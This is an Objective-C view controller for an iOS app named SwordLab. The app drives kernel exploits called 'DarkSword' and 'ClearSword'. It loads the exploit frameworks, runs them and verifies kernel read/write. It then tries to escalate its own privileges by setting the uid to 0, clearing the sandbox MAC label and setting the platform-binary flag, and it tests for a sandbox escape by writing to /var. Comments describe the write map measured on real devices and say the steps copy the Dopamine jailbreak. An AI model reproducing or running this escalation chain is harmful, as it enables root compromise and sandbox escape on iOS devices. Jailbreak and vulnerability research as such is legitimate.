#import "ViewController.h"

#import <dlfcn.h>
#import <pthread.h>
#include <stdio.h>
#include <string.h>
#import <sys/utsname.h>
#import <unistd.h>

#include "SwordExports.h"

typedef int (*exploit_init_fn)(const char *flavor);
typedef int (*sword_kernel_info_fn)(uint64_t *base, uint64_t *slide);
typedef int (*sword_read_kernel_fn)(uint64_t address, void *buffer, size_t size);
typedef int (*sword_post_run_protected_fn)(int action, char *report,
                                          size_t report_size);

@interface ViewController ()
@property (nonatomic, strong) UITextView *logView;
@property (nonatomic, strong) UISegmentedControl *exploitSelector;
@property (nonatomic, strong) UIButton *runButton;
@property (nonatomic, strong) UIButton *clipboardButton;
@property (nonatomic, strong) UIButton *mapButton;
@property (nonatomic, strong) UIButton *flagButton;
@property (nonatomic, strong) UIButton *slot0Button;
@property (nonatomic, strong) UILabel *statusLabel;
@property (nonatomic, strong) UIActivityIndicatorView *activityIndicator;
@property (nonatomic, strong) NSMutableString *pendingLog;
@property (nonatomic) BOOL logCaptureStarted;
@property (nonatomic, strong) dispatch_source_t logSource;
@property (nonatomic) BOOL hasRun;
@property (nonatomic) BOOL postBusy;
@property (nonatomic) void *activeModuleHandle;
@end

@implementation ViewController

- (void)viewDidLoad
{
    [super viewDidLoad];
    self.view.backgroundColor = UIColor.blackColor;
    self.pendingLog = [NSMutableString string];

    UILabel *titleLabel = [[UILabel alloc] init];
    titleLabel.text = @"SwordLab";
    titleLabel.textColor = UIColor.whiteColor;
    titleLabel.font = [UIFont systemFontOfSize:26 weight:UIFontWeightSemibold];

    UILabel *subtitleLabel = [[UILabel alloc] init];
    subtitleLabel.text = @"DarkSword / ClearSword native KRW test";
    subtitleLabel.textColor = [UIColor colorWithWhite:0.65 alpha:1.0];
    subtitleLabel.font = [UIFont systemFontOfSize:13 weight:UIFontWeightRegular];

    self.exploitSelector = [[UISegmentedControl alloc]
        initWithItems:@[@"DarkSword", @"ClearSword"]];
    self.exploitSelector.selectedSegmentIndex = 0;
    self.exploitSelector.backgroundColor = [UIColor colorWithWhite:0.12 alpha:1.0];
    self.exploitSelector.selectedSegmentTintColor = [UIColor colorWithWhite:0.28 alpha:1.0];
    [self.exploitSelector setTitleTextAttributes:@{NSForegroundColorAttributeName: UIColor.whiteColor}
                                       forState:UIControlStateNormal];
    [self.exploitSelector setTitleTextAttributes:@{NSForegroundColorAttributeName: UIColor.whiteColor}
                                       forState:UIControlStateSelected];

    self.runButton = [self buttonWithTitle:@"Run Exploit" action:@selector(runTapped)];
    self.clipboardButton = [self buttonWithTitle:@"Copy All" action:@selector(copyTapped)];
    self.clipboardButton.backgroundColor = [UIColor colorWithWhite:0.20 alpha:1.0];

    // Read-only: prints the credential / MAC-label layout measured from live
    // memory, so a wrong assumption costs a screenshot instead of a reboot.
    self.mapButton = [self buttonWithTitle:@"Map Label" action:@selector(mapTapped)];
    self.mapButton.enabled = NO;
    self.mapButton.alpha = 0.5;
    self.mapButton.backgroundColor = [UIColor colorWithWhite:0.16 alpha:1.0];

    // Writes one kernel int at a time, then puts it back. Kept separate from the automatic
    // sequence on purpose: it is the only elevation idea the measured write map leaves open,
    // because every write into the credential and label zones is refused by the destination
    // page while writes into kernel __DATA land.
    self.flagButton = [self buttonWithTitle:@"MAC Flags" action:@selector(flagTapped)];
    self.flagButton.enabled = NO;
    self.flagButton.alpha = 0.5;
    self.flagButton.backgroundColor = [UIColor colorWithWhite:0.20 alpha:1.0];

    // Follows mac_label slot 0, which the zone map says points outside the read-only region,
    // and measures that object with a write it immediately reverses. Separate button because
    // following a pointer is the step this project has been panicked for before.
    self.slot0Button = [self buttonWithTitle:@"Slot 0" action:@selector(slot0Tapped)];
    self.slot0Button.enabled = NO;
    self.slot0Button.alpha = 0.5;
    self.slot0Button.backgroundColor = [UIColor colorWithWhite:0.24 alpha:1.0];

    UIButton *clearButton = [self buttonWithTitle:@"Clear" action:@selector(clearTapped)];
    clearButton.backgroundColor = [UIColor colorWithWhite:0.14 alpha:1.0];

    self.statusLabel = [[UILabel alloc] init];
    self.statusLabel.text = @"Ready — one run per app launch";
    self.statusLabel.textColor = [UIColor colorWithWhite:0.70 alpha:1.0];
    self.statusLabel.font = [UIFont monospacedSystemFontOfSize:12 weight:UIFontWeightRegular];
    self.statusLabel.numberOfLines = 2;

    self.activityIndicator = [[UIActivityIndicatorView alloc]
        initWithActivityIndicatorStyle:UIActivityIndicatorViewStyleMedium];
    self.activityIndicator.color = UIColor.whiteColor;
    self.activityIndicator.hidesWhenStopped = YES;

    self.logView = [[UITextView alloc] init];
    self.logView.editable = NO;
    self.logView.selectable = YES;
    self.logView.backgroundColor = [UIColor colorWithRed:0.035 green:0.040 blue:0.050 alpha:1.0];
    self.logView.textColor = [UIColor colorWithRed:0.75 green:0.92 blue:0.80 alpha:1.0];
    self.logView.font = [UIFont monospacedSystemFontOfSize:11 weight:UIFontWeightRegular];
    self.logView.textContainerInset = UIEdgeInsetsMake(12, 10, 12, 10);
    self.logView.layer.cornerRadius = 10;
    self.logView.layer.borderWidth = 1;
    self.logView.layer.borderColor = [UIColor colorWithWhite:0.20 alpha:1.0].CGColor;
    self.logView.alwaysBounceVertical = YES;

    UIStackView *buttonRow = [[UIStackView alloc] initWithArrangedSubviews:
                              @[self.runButton, self.mapButton, self.flagButton, self.slot0Button,
                                 self.clipboardButton, clearButton]];
    buttonRow.axis = UILayoutConstraintAxisHorizontal;
    buttonRow.spacing = 8;
    buttonRow.distribution = UIStackViewDistributionFillEqually;

    UIStackView *statusRow = [[UIStackView alloc] initWithArrangedSubviews:
                              @[self.activityIndicator, self.statusLabel]];
    statusRow.axis = UILayoutConstraintAxisHorizontal;
    statusRow.spacing = 8;
    statusRow.alignment = UIStackViewAlignmentCenter;

    UIStackView *stack = [[UIStackView alloc] initWithArrangedSubviews:
                          @[titleLabel, subtitleLabel, self.exploitSelector,
                            buttonRow, statusRow, self.logView]];
    stack.axis = UILayoutConstraintAxisVertical;
    stack.spacing = 10;
    stack.translatesAutoresizingMaskIntoConstraints = NO;
    [self.view addSubview:stack];

    UILayoutGuide *safe = self.view.safeAreaLayoutGuide;
    [NSLayoutConstraint activateConstraints:@[
        [stack.leadingAnchor constraintEqualToAnchor:safe.leadingAnchor constant:14],
        [stack.trailingAnchor constraintEqualToAnchor:safe.trailingAnchor constant:-14],
        [stack.topAnchor constraintEqualToAnchor:safe.topAnchor constant:12],
        [stack.bottomAnchor constraintEqualToAnchor:safe.bottomAnchor constant:-12],
        [self.logView.heightAnchor constraintGreaterThanOrEqualToConstant:220],
    ]];

    [self startLogCapture];
    [self appendLog:@"SwordLab started\n"];
    [self appendLog:[NSString stringWithFormat:@"Device: %@\n", self.deviceDescription]];
    [self appendLog:[NSString stringWithFormat:@"System: %@ %@\n",
                     UIDevice.currentDevice.systemName,
                     UIDevice.currentDevice.systemVersion]];
    [self appendLog:@"Press Run Exploit. After KRW verification the app measures the "
             @"transport, then attempts the real credential and MAC-label writes; every "
             @"write is verified by readback and reverted. Measured on this device: stores "
             @"land in the socket and inpcb zones (4099 -> 4100 was written, read back and "
             @"restored), while copies into the credential and MAC-label zones return "
             @"EFAULT even though reads from them work. Startup state below is before any "
             @"of that."];

    NSError *varError = nil;
    NSArray *varItems = [NSFileManager.defaultManager
        contentsOfDirectoryAtPath:@"/var" error:&varError];
    [self appendLog:[NSString stringWithFormat:
        @"Startup: uid=%u gid=%u; /var %@\n",
        getuid(), getgid(),
        varItems ? [NSString stringWithFormat:@"readable (%lu entries)",
                    (unsigned long)varItems.count]
                 : [NSString stringWithFormat:@"denied (%@)",
                    varError.localizedDescription ?: @"unknown error"]]];
}

- (UIButton *)buttonWithTitle:(NSString *)title action:(SEL)action
{
    UIButton *button = [UIButton buttonWithType:UIButtonTypeSystem];
    [button setTitle:title forState:UIControlStateNormal];
    [button setTitleColor:UIColor.whiteColor forState:UIControlStateNormal];
    button.titleLabel.font = [UIFont systemFontOfSize:15 weight:UIFontWeightSemibold];
    button.backgroundColor = [UIColor colorWithRed:0.18 green:0.38 blue:0.80 alpha:1.0];
    button.layer.cornerRadius = 8;
    [button.heightAnchor constraintEqualToConstant:42].active = YES;
    [button addTarget:self action:action forControlEvents:UIControlEventTouchUpInside];
    return button;
}

- (NSString *)deviceDescription
{
    struct utsname info;
    if (uname(&info) == 0) {
        return [NSString stringWithFormat:@"%s (machine %s)",
                info.nodename, info.machine];
    }
    return UIDevice.currentDevice.model;
}

- (void)appendLog:(NSString *)text
{
    if (text.length == 0) {
        return;
    }
    @synchronized (self.pendingLog) {
        [self.pendingLog appendString:text];
    }
    dispatch_async(dispatch_get_main_queue(), ^{
        NSString *chunk;
        @synchronized (self.pendingLog) {
            chunk = [self.pendingLog copy];
            [self.pendingLog setString:@""];
        }
        if (chunk.length == 0 || !self.logView) {
            return;
        }
        self.logView.text = [self.logView.text stringByAppendingString:chunk];
        if (self.logView.text.length > 0) {
            NSRange bottom = NSMakeRange(self.logView.text.length - 1, 1);
            [self.logView scrollRangeToVisible:bottom];
        }
    });
}

- (void)startLogCapture
{
    if (self.logCaptureStarted) {
        return;
    }
    self.logCaptureStarted = YES;

    int descriptors[2];
    if (pipe(descriptors) != 0) {
        return;
    }
    dup2(descriptors[1], STDOUT_FILENO);
    dup2(descriptors[1], STDERR_FILENO);
    close(descriptors[1]);
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);

    int readFD = descriptors[0];
    dispatch_queue_t queue = dispatch_get_global_queue(QOS_CLASS_UTILITY, 0);
    dispatch_source_t source = dispatch_source_create(DISPATCH_SOURCE_TYPE_READ,
                                                       (uintptr_t)readFD,
                                                       0,
                                                       queue);
    self.logSource = source;
    dispatch_source_set_event_handler(source, ^{
        char buffer[4096];
        ssize_t count = read(readFD, buffer, sizeof(buffer));
        if (count > 0) {
            NSString *text = [[NSString alloc]
                initWithBytes:buffer length:(NSUInteger)count
                     encoding:NSUTF8StringEncoding];
            if (!text) {
                text = [[NSString alloc]
                    initWithBytes:buffer length:(NSUInteger)count
                         encoding:NSISOLatin1StringEncoding];
            }
            [self appendLog:text ?: @""];
        }
    });
    dispatch_source_set_cancel_handler(source, ^{
        close(readFD);
    });
    dispatch_resume(source);
}

- (void)flagTapped
{
    if (!self.activeModuleHandle || self.postBusy) {
        return;
    }
    int (*runProtected)(int, char *, size_t) = (int (*)(int, char *, size_t))
        dlsym(self.activeModuleHandle, "sword_post_run_protected");
    if (!runProtected) {
        [self appendLog:@"[sword] no post-KRW export in the loaded module\n"];
        return;
    }
    self.postBusy = YES;
    [self appendLog:@"\n=== MAC FLAG TEST (one int at a time) ===\n"];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        char report[24576] = {0};
        int result = runProtected(SWORD_POST_ACTION_MACFLAG, report, sizeof(report));
        NSString *text = [self stringFromReport:report capacity:sizeof(report)];
        dispatch_async(dispatch_get_main_queue(), ^{
            self.postBusy = NO;
            [self appendLog:text];
            self.statusLabel.text = [NSString stringWithFormat:
                @"MAC flag test finished (result %d)", result];
        });
    });
}

- (void)slot0Tapped
{
    if (!self.activeModuleHandle || self.postBusy) {
        return;
    }
    int (*runProtected)(int, char *, size_t) = (int (*)(int, char *, size_t))
        dlsym(self.activeModuleHandle, "sword_post_run_protected");
    if (!runProtected) {
        [self appendLog:@"[sword] no post-KRW export in the loaded module\n"];
        return;
    }
    self.postBusy = YES;
    [self appendLog:@"\n=== LABEL SLOT 0 TARGET ===\n"];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        char report[24576] = {0};
        int result = runProtected(SWORD_POST_ACTION_SLOT0, report, sizeof(report));
        NSString *text = [self stringFromReport:report capacity:sizeof(report)];
        dispatch_async(dispatch_get_main_queue(), ^{
            self.postBusy = NO;
            [self appendLog:text];
            self.statusLabel.text = [NSString stringWithFormat:
                @"Slot 0 probe finished (result %d)", result];
        });
    });
}

- (void)mapTapped
{
    if (!self.activeModuleHandle || self.postBusy) {
        return;
    }
    int (*runProtected)(int, char *, size_t) = (int (*)(int, char *, size_t))
        dlsym(self.activeModuleHandle, "sword_post_run_protected");
    if (!runProtected) {
        [self appendLog:@"[sword] no post-KRW export in the loaded module\n"];
        return;
    }
    self.postBusy = YES;
    [self appendLog:@"\n=== MAP LABEL (read only) ===\n"];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        char report[24576] = {0};
        int result = runProtected(SWORD_POST_ACTION_MAP, report, sizeof(report));
        NSString *text = [self stringFromReport:report capacity:sizeof(report)];
        dispatch_async(dispatch_get_main_queue(), ^{
            self.postBusy = NO;
            [self appendLog:text];
            self.statusLabel.text = [NSString stringWithFormat:
                @"Label map written (read only, result %d)", result];
        });
    });
}

- (void)runTapped
{
    if (self.hasRun) {
        return;
    }
    self.hasRun = YES;
    self.runButton.enabled = NO;
    self.exploitSelector.enabled = NO;
    self.runButton.alpha = 0.5;
    [self.activityIndicator startAnimating];

    BOOL useDarkSword = self.exploitSelector.selectedSegmentIndex == 0;
    NSString *moduleName = useDarkSword ? @"DarkSword" : @"ClearSword";
    self.statusLabel.text = [NSString stringWithFormat:@"Running %@…", moduleName];
    [self appendLog:[NSString stringWithFormat:@"\n=== Starting %@ ===\n", moduleName]];

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        int result = [self runExploitNamed:moduleName];
        dispatch_async(dispatch_get_main_queue(), ^{
            if (result == 0) {
                self.statusLabel.text = @"KRW verified — read-only inspection…";
                [self runAutomaticPostChecks];
            }
            else {
                [self.activityIndicator stopAnimating];
                self.statusLabel.text = [NSString stringWithFormat:
                    @"Failed (%d) — see log", result];
            }
            self.runButton.enabled = NO;
        });
    });
}

- (int)runExploitNamed:(NSString *)moduleName
{
    struct utsname info;
    if (uname(&info) == 0) {
        int modelNumber = 0;
        if (sscanf(info.machine, "iPhone%d,", &modelNumber) == 1 && modelNumber >= 17) {
            fprintf(stderr, "[sword] %s uses the A18+ path. The native DarkSword "
                            "pe_v2 and ClearSword A18 implementations are not "
                            "present in the upstream snapshots.\n", info.machine);
            return 100;
        }
    }

    NSString *frameworksPath = [NSBundle.mainBundle.bundlePath
        stringByAppendingPathComponent:@"Frameworks"];
    NSString *frameworkPath = [[frameworksPath
        stringByAppendingPathComponent:[moduleName stringByAppendingString:@".framework"]]
        stringByAppendingPathComponent:moduleName];

    fprintf(stderr, "[sword] Loading %s\n", frameworkPath.UTF8String);
    void *handle = dlopen(frameworkPath.fileSystemRepresentation, RTLD_NOW | RTLD_LOCAL);
    if (!handle) {
        const char *error = dlerror();
        fprintf(stderr, "[sword] dlopen failed: %s\n", error ?: "unknown error");
        return 101;
    }
    self.activeModuleHandle = handle;
    dispatch_async(dispatch_get_main_queue(), ^{
        self.mapButton.enabled = YES;
        self.mapButton.alpha = 1.0;
        self.flagButton.enabled = YES;
        self.flagButton.alpha = 1.0;
        self.slot0Button.enabled = YES;
        self.slot0Button.alpha = 1.0;
    });

    // Say which escape revision is installed before anything runs: a panic log
    // cannot identify its own build, and guessing wastes a device reboot.
    const char *(*buildIdFn)(void) = (const char *(*)(void))dlsym(
        handle, "sword_support_build_id");
    if (buildIdFn) {
        const char *buildId = buildIdFn();
        [self appendLog:[NSString stringWithFormat:@"[sword] escape build %@\n",
                         buildId ? @(buildId) : @"(unknown)"]];
    }

    exploit_init_fn exploit_init = (exploit_init_fn)dlsym(handle, "sword_run_exploit");
    if (!exploit_init) {
        fprintf(stderr, "[sword] sword_run_exploit symbol not found\n");
        return 102;
    }

    fprintf(stderr, "[sword] Calling sword_run_exploit(\"default\")\n");
    int result = exploit_init("default");
    fprintf(stderr, "[sword] exploit_init returned %d\n", result);
    if (result != 0) {
        return 200 + (result & 0x7f);
    }

    sword_kernel_info_fn kernelInfo =
        (sword_kernel_info_fn)dlsym(handle, "sword_get_kernel_info");
    sword_read_kernel_fn readKernel =
        (sword_read_kernel_fn)dlsym(handle, "sword_read_kernel");
    if (!kernelInfo || !readKernel) {
        fprintf(stderr, "[sword] verification exports not found\n");
        return 201;
    }

    uint64_t kernelBase = 0, kernelSlide = 0;
    if (kernelInfo(&kernelBase, &kernelSlide) != 0 || kernelBase == 0) {
        fprintf(stderr, "[sword] kernel base unavailable\n");
        return 202;
    }
    fprintf(stderr, "[sword] kernel_base  = %#llx\n", kernelBase);
    fprintf(stderr, "[sword] kernel_slide = %#llx\n", kernelSlide);

    uint64_t magic = 0;
    int readResult = readKernel(kernelBase, &magic, sizeof(magic));
    fprintf(stderr, "[sword] kernel magic  = %#llx (read result %d)\n",
            magic, readResult);
    if (readResult != 0 || (uint32_t)magic != 0xfeedfacf) {
        fprintf(stderr, "[sword] KRW verification failed\n");
        return 203;
    }

    fprintf(stderr, "[sword] KRW verification succeeded\n");
    return 0;
}

- (NSString *)stringFromReport:(const char *)report capacity:(size_t)capacity
{
    size_t length = strnlen(report, capacity);
    NSString *text = [[NSString alloc]
        initWithBytes:report length:length encoding:NSUTF8StringEncoding];
    if (!text) {
        text = [[NSString alloc]
            initWithBytes:report length:length
                 encoding:NSISOLatin1StringEncoding];
    }
    return text ?: @"";
}

- (void)runAutomaticPostChecks
{
    if (self.postBusy) {
        return;
    }
    if (!self.activeModuleHandle) {
        self.statusLabel.text = @"KRW verified — post-check unavailable";
        [self.activityIndicator stopAnimating];
        return;
    }
    sword_post_run_protected_fn runProtected =
        (sword_post_run_protected_fn)dlsym(self.activeModuleHandle,
                                           "sword_post_run_protected");
    if (!runProtected) {
        [self appendLog:@"[sword] protected post-KRW export not found\n"];
        self.statusLabel.text = @"KRW verified — post-check unavailable";
        [self.activityIndicator stopAnimating];
        return;
    }

    self.postBusy = YES;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        // Step 1 - resolve offsets and the credential read-only. This prints the
        // version/chip table result and the live-kernel probe report.
        char inspectReport[16384] = {0};
        int inspectResult = runProtected(SWORD_POST_ACTION_INSPECT,
                                         inspectReport, sizeof(inspectReport));
        NSString *inspectText = [self stringFromReport:inspectReport
                                              capacity:sizeof(inspectReport)];

        // Step 2 - elevate this process, exactly the way Dopamine's
        // -[DOJailbreaker elevatePrivileges] does: uid/gid/svuid/svgid to 0,
        // then the MAC label sandbox slot to -1, then CS_PLATFORM_BINARY.
        char unsandboxReport[16384] = {0};
        char diagReport[24576] = {0};
        int diagResult = runProtected(SWORD_POST_ACTION_DIAG, diagReport,
                                      sizeof(diagReport));
        [self appendLog:[NSString stringWithFormat:@"\n=== DIAGNOSTIC (result %d) ===\n",
                         diagResult]];
        [self appendLog:[self stringFromReport:diagReport capacity:sizeof(diagReport)]];

        int unsandboxResult = runProtected(SWORD_POST_ACTION_UNSANDBOX,
                                           unsandboxReport,
                                           sizeof(unsandboxReport));
        NSString *unsandboxText = [self stringFromReport:unsandboxReport
                                                capacity:sizeof(unsandboxReport)];

        // Step 3 - verify from the outside: ids, /var listing, a real write.
        char verifyReport[16384] = {0};
        int verifyFlags = runProtected(SWORD_POST_ACTION_VERIFY, verifyReport,
                                       sizeof(verifyReport));
        NSString *verifyText = [self stringFromReport:verifyReport
                                             capacity:sizeof(verifyReport)];

        // Step 4 - an out-of-container filesystem probe that only succeeds once
        // the sandbox is really gone.
        NSArray<NSString *> *varEntries = nil;
        NSError *probeError = nil;
        varEntries = [[NSFileManager defaultManager]
            contentsOfDirectoryAtPath:@"/var" error:&probeError];
        NSString *probeText = varEntries
            ? [NSString stringWithFormat:@"/var listing succeeded, %lu entries\n",
                                         (unsigned long)varEntries.count]
            : [NSString stringWithFormat:@"/var listing failed: %@\n",
                                         probeError.localizedDescription ?: @"unknown"];

        dispatch_async(dispatch_get_main_queue(), ^{
            self.postBusy = NO;
            [self.activityIndicator stopAnimating];

            BOOL escaped = (verifyFlags & SWORD_VERIFY_ROOT_IDS) &&
                           (verifyFlags & SWORD_VERIFY_VAR_WRITE);

            if (unsandboxResult == -1000 || inspectResult == -1000) {
                self.statusLabel.text =
                    @"KRW OK — transport aborted a post-KRW step; app stayed alive";
            }
            else if (escaped) {
                self.statusLabel.text = @"UNSANDBOXED — uid 0, /var writable";
            }
            else if (verifyFlags & SWORD_VERIFY_ROOT_IDS) {
                self.statusLabel.text = @"root ids OK — sandbox still gating files";
            }
            else if (unsandboxResult < 0) {
                self.statusLabel.text = [NSString stringWithFormat:
                    @"KRW OK — elevation incomplete (%d)", unsandboxResult];
            }
            else {
                self.statusLabel.text = @"KRW OK — elevation incomplete";
            }

            [self appendLog:[NSString stringWithFormat:
                @"\n=== Offset resolution and inspection (result %d) ===\n%@\n",
                inspectResult, inspectText]];
            [self appendLog:[NSString stringWithFormat:
                @"\n=== Privilege elevation (result %d) ===\n%@\n",
                unsandboxResult, unsandboxText]];
            [self appendLog:[NSString stringWithFormat:
                @"\n=== Post-escape verification (flags %#x) ===\n%@\n",
                verifyFlags, verifyText]];
            [self appendLog:[NSString stringWithFormat:
                @"\n=== Filesystem probe ===\n%@\n", probeText]];
        });
    });
}

- (void)copyTapped
{
    UIPasteboard.generalPasteboard.string = self.logView.text ?: @"";
    self.statusLabel.text = @"Log copied to clipboard";
}

- (void)clearTapped
{
    self.logView.text = @"";
    @synchronized (self.pendingLog) {
        [self.pendingLog setString:@""];
    }
}

@end
